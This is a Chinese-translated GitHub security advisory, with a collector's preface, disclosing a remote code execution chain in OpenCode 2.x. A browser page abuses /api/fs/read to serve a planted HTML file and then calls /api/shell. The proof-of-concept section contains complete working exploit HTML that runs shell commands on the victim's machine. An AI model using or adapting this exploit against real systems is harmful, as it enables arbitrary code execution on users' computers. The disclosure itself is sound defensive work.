---
title: "OpenCode 2.x 通过 /api/fs/read/ 的远程代码执行漏洞（GHSA-6rrh-crf8-pfvx）"
linkTitle: "2.x 远程代码执行公告"
date: 2026-12-12
originalTitle: "Remote code execution in OpenCode 2.x via /api/fs/read/"
sourceUrl: "https://github.com/anomalyco/opencode/security/advisories/GHSA-6rrh-crf8-pfvx"
altUrls: []
author: "christophetd"
publisher: "OpenCode（Anomaly）"
language: en
fidelity: 全文
translation: 已翻译
collectedAt: 2026-12-15
tags: [安全]
products: [opencode]
---

{{< source-info >}}

**收录说明**：经 GitHub API 取 OpenCode 官方仓库安全公告 GHSA-6rrh-crf8-pfvx 的正文（description），原文存为 `original.md`；公告元数据不在正文中，据 API 字段写入本说明与摘要：严重性 high，受影响 npm 包 `@opencode/cli` 为 2.0.0 至 2.2.6 之前，修复版本 2.2.6，报告者 christophetd，CWE-79 与 CWE-693，尚无 CVE 编号和 CVSS 分数。公告正文注明由人工撰写，含完整 PoC HTML。

**内容摘要**：GitHub 安全公告 GHSA-6rrh-crf8-pfvx 披露 OpenCode 2.x 的远程代码执行漏洞，严重性 high，影响 npm 包 `@opencode/cli` 2.0.0 至 2.2.6 之前，2.2.6 已修复，报告者为 christophetd，尚无 CVE 编号或 CVSS 分数。漏洞串联两个本地 API 端点：`GET /api/fs/read/FILE?location[directory]=DIR` 按文件扩展名返回内容且不带 `Content-Security-Policy`、`X-Content-Type-Options`、`Content-Disposition` 等安全头，`POST /api/shell` 可执行任意命令。任意 HTTPS 网页可先让浏览器把恶意 HTML 下载到用户的 `Downloads` 目录，再顶层跳转到 `http://127.0.0.1:49374/api/fs/read/malicious.html?location[directory]=Downloads`，使浏览器在 OpenCode Web UI 源下执行该页面脚本，并以 `credentials: "include"` 调用 `/api/shell`。利用前提是浏览器在过去 30 天内完成过 `opencode pair`（公告也提到缓存了有效 HTTP Basic 凭据的情况），因为 2.x 的 Web UI 在后台持续运行；公告没有给出 CVSS 分数，但附有完整 PoC HTML。

**保留理由**：记录 OpenCode 2.x 本地后台服务把文件读取接口与 shell 执行接口暴露给浏览器页面时的完整利用链、受影响版本和修复版本，补充了首批未收的官方安全公告，可用于分析本地常驻 server 的攻击面。

---

*注：本报告由人工撰写*

### 摘要

任意网页都可以触发下载一个恶意 HTML 文件，并通过滥用 `/api/fs/read` API 端点，让该文件在 OpenCode Web UI 源的上下文中（http://127.0.0.1:49374/）被提供。这导致任意远程代码执行。

除非浏览器缓存了有效的 HTTP Basic 凭据，否则密码保护会阻止未经认证的请求；如果缓存了凭据，跨站点的顶层表单导航可以携带这些凭据。

### 详情

此漏洞串联了两个 OpenCode API 端点：
- `GET /api/fs/read/FILE?location[directory]=DIR` 从文件系统提供文件，其 content-type 由文件扩展名推导而来，并且没有 `Content-Security-Policy` / `X-Content-Type-Options` / `Content-Disposition` 等特定安全头。
- `POST /api/shell` 执行任意命令。

该利用方式如下：

- 步骤 1：在用户的下载文件夹中放置一个带恶意代码的 HTML 文件。任何网页都可以轻松做到这一点，不需要用户交互或批准，包括在最新版本的 Chrome 上（假设页面通过 HTTPS 提供）。

- 步骤 2：重定向（顶层导航）到 `http://127.0.0.1:49374/api/fs/read/malicious.html?location%5Bdirectory%5D=Downloads`。OpenCode 会带着 `Content-Type: text/html` 响应头提供该恶意 HTML 文件。

- 步骤 3：浏览器在 OpenCode 源的上下文中执行该 HTML 文件中的恶意 JavaScript。该恶意 JavaScript 文件以 `credentials: "include"` 调用 `/api/shell`，在系统上执行任意命令。

### 概念验证

- 确保你在过去 30 天内运行过 `opencode pair`。
- 浏览到任何 HTTPS 域名上包含以下利用代码的网页：

```html

<!doctype html>
<html><body>
<h2>POC</h2>
<script>
const payload = `<!doctype html>
  <html>
  <body>
    <h1>POC Step 2</h1>
    
    <script>
    fetch("/api/shell", {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      credentials:"include",
      body:JSON.stringify({
        command:"id > /tmp/pwned && date >> /tmp/pwned && open /System/Applications/Calculator.app"})
      })
      <\/script>
      </body>
      </html>`;

// Step 1: Plant the malicious file in ~/Downloads. Doesn't require user interaction
const a = document.createElement("a");
a.href = URL.createObjectURL(new Blob([payload], {type: "text/html"}));
a.download = "malicious.html";
document.body.appendChild(a);
a.click();

// Then, have the vulnerable OpenCode API endpoint serve the HTML page, which will be interpreted as such
setTimeout(() => {
  window.location = "http://127.0.0.1:49374/api/fs/read/malicious.html?location%5Bdirectory%5D=Downloads";
}, 2500);
</script>
</body>
</html>
```

### 影响

任何提供恶意页面的网站都可以在 OpenCode 2.x 用户身上触发恶意代码，前提是该用户在过去 30 天内至少完成过一次 https://opencode.ai/v2/docs/cli/web/#access。请注意，在 OpenCode 2.x 中，即使用户没有主动使用 OpenCode，Web UI 也会在后台运行。
